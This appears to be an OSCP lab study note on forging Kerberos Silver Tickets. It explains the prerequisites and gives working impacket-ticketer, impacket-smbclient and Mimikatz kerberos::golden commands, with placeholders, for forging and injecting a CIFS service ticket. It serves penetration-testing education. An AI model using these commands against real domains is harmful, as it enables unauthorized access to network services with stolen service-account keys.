# Silver Ticket

## Objective

Understand how a service ticket can be forged for a particular service when the relevant service-account key is known.

This is an advanced technique. It is not a normal next step after finding Kerberos open.

## 1. How it works

A Silver Ticket is a forged Kerberos service ticket (TGS) for a specific service.

A service ticket is protected using key material associated with the account running the service. If that service-account key is compromised, an attacker may be able to construct a ticket for the service without asking the KDC to issue that service ticket.

The ticket is service-scoped. A ticket forged for CIFS/SMB is not automatically a ticket for HTTP or MSSQL.

A Silver Ticket differs from:
- **Golden Ticket:** forged TGT using the KRBTGT secret.
- **Pass-the-Ticket:** reuses a ticket that already exists.
- **Kerberoasting:** requests service-ticket material from the KDC for offline password auditing.

## 2. Prerequisites

You need the correct details for the target service:

- The service account's NT hash or supported AES key.
- The domain DNS FQDN and domain SID.
- The exact target service SPN, such as cifs/fileserver.corp.example.local.
- The ticket identity and authorization data to represent.
- A reachable target service that accepts the relevant Kerberos ticket.

Knowing an SPN is not enough. The critical secret is the service account's key. A normal domain user's password or NT hash is not automatically the service account key.

## 3. Gather the required service and domain details

Record:
- Domain FQDN.
- Domain SID.
- Target hostname and service.
- Exact SPN.
- Service account that owns that SPN.
- Relevant account/group information for the identity represented in the ticket.

### Windows, PowerShell

With the ActiveDirectory module:

~~~powershell
# Display the current domain SID.
(Get-ADDomain).DomainSID.Value

# Find the SPN registered on the service account.
Get-ADUser -Identity __SPN_ACCOUNT__ -Properties ServicePrincipalName |
    Select-Object SamAccountName, ServicePrincipalName
~~~

### Windows, CMD.exe

~~~cmd
REM Display the current domain user's SID.
whoami /user
~~~

The user SID ends with that user's relative ID (RID). For a domain user, the part before the final RID is the domain SID. This is a way to derive the SID prefix for the current domain identity, not a general-purpose directory query. If you are running as a local account, this will show a local machine SID instead.

There is no direct native CMD command that provides the same structured domain and SPN properties as the ActiveDirectory PowerShell module. setspn.exe can query SPNs, but it does not replace the domain SID query.

## 4. Create a service ticket with Impacket

The following example creates a ticket for the CIFS service on the target host. Use the exact service SPN discovered in the lab.

**Kali / Linux**

~~~bash
# Create a forged service ticket using the target service account's NT hash.
impacket-ticketer -nthash __SERVICE_ACCOUNT_NT_HASH__ -domain-sid __DOMAIN_SID__ -domain __DOMAIN_FQDN__ -spn cifs/__TARGET_HOST__ __TICKET_USER__
~~~

The created ticket cache is commonly saved as TICKET_USER.ccache.

~~~bash
# Select the generated ticket cache.
export KRB5CCNAME=__TICKET_CACHE__

# Inspect the ticket cache.
klist

# Present the ticket to the target SMB service.
impacket-smbclient '__DOMAIN_FQDN__/__TICKET_USER__@__TARGET_HOST__' -k -no-pass
~~~

### Important arguments

| Part | Type | Meaning |
|---|---|---|
| impacket-ticketer | Tool | Creates a forged Kerberos ticket |
| -nthash | Flag | Supplies the relevant service account NT hash |
| -domain-sid | Flag | Supplies the domain SID |
| -domain | Flag | Supplies the DNS domain name |
| -spn | Flag | Sets the target service principal |
| __TICKET_USER__ | Argument | Identity name represented in the ticket |
| KRB5CCNAME | Environment variable | Selects the created cache |
| -k | Flag | Uses Kerberos authentication |
| -no-pass | Flag | Does not prompt for a password |

The example is for a CIFS service ticket. For another service, use that service's correct SPN and its corresponding client tool. The ticket will not magically change into a ticket for another service.

## 5. Windows alternative: Mimikatz

Mimikatz can construct and inject a Silver Ticket. The service, target host and service-account key must match the ticket you intend to create.

**PowerShell**

~~~powershell
# Create and inject a Silver Ticket for the CIFS service on the target host.
.\mimikatz.exe "kerberos::golden /domain:__DOMAIN_FQDN__ /sid:__DOMAIN_SID__ /target:__TARGET_HOST__ /service:cifs /rc4:__SERVICE_ACCOUNT_NT_HASH__ /user:__TICKET_USER__ /ptt" "exit"
~~~

**CMD.exe**

~~~cmd
REM Create and inject a Silver Ticket for the CIFS service on the target host.
mimikatz.exe "kerberos::golden /domain:__DOMAIN_FQDN__ /sid:__DOMAIN_SID__ /target:__TARGET_HOST__ /service:cifs /rc4:__SERVICE_ACCOUNT_NT_HASH__ /user:__TICKET_USER__ /ptt" "exit"
~~~

The Mimikatz command name is kerberos::golden for both forged-ticket types. For a Silver Ticket, the service and target arguments identify the service ticket being built. For a Golden Ticket, the KRBTGT key is used and those service-target arguments are omitted.

Verify the current logon session afterwards:

**PowerShell**

~~~powershell
# List Kerberos tickets in the current logon session.
klist
~~~

**CMD.exe**

~~~cmd
REM List Kerberos tickets in the current logon session.
klist
~~~

## 6. Why a forged ticket may still fail

A service ticket is not a universal administrator token. The service, domain and authorization data must line up.

Check:
- Correct service account key.
- Correct service SPN and target hostname.
- Correct domain SID and realm.
- Ticket encryption type supported by the service.
- Ticket time validity.
- PAC and group information expected by the service.
- Whether the service performs additional validation with the Domain Controller.

Some services and configurations perform PAC validation or other checks that can affect whether a forged ticket is accepted.

## 7. Common problems

| Symptom | Checks |
|---|---|
| Ticket rejected immediately | Check service key, domain SID, SPN, hostname and encryption type |
| SMB ticket does not work against HTTP | A CIFS ticket is not an HTTP ticket; create/use the correct service ticket |
| Authentication works but access is denied | Check the represented identity's group/authorization data and resource permissions |
| Ticket not visible on Windows | Verify that it was injected into the expected logon session |
| Wrong domain or SID errors | Reconfirm values from the actual domain |

## OSCP notes

The important recognition point is the prerequisite: a service account key is required. An SPN alone does not give you that key. A Silver Ticket is service-specific and does not automatically provide broad domain access.

Do not confuse the service's port with the KDC port. A forged CIFS ticket is presented to the SMB service, commonly over TCP 445.

## References

- [Impacket - ticketer.py](https://github.com/fortra/impacket/blob/master/examples/ticketer.py)
- [Mimikatz](https://github.com/gentilkiwi/mimikatz)
- [MITRE ATT&CK - Silver Ticket](https://attack.mitre.org/techniques/T1558/002/)
- [Microsoft - Kerberos authentication overview](https://learn.microsoft.com/en-us/windows-server/security/kerberos/kerberos-authentication-overview)
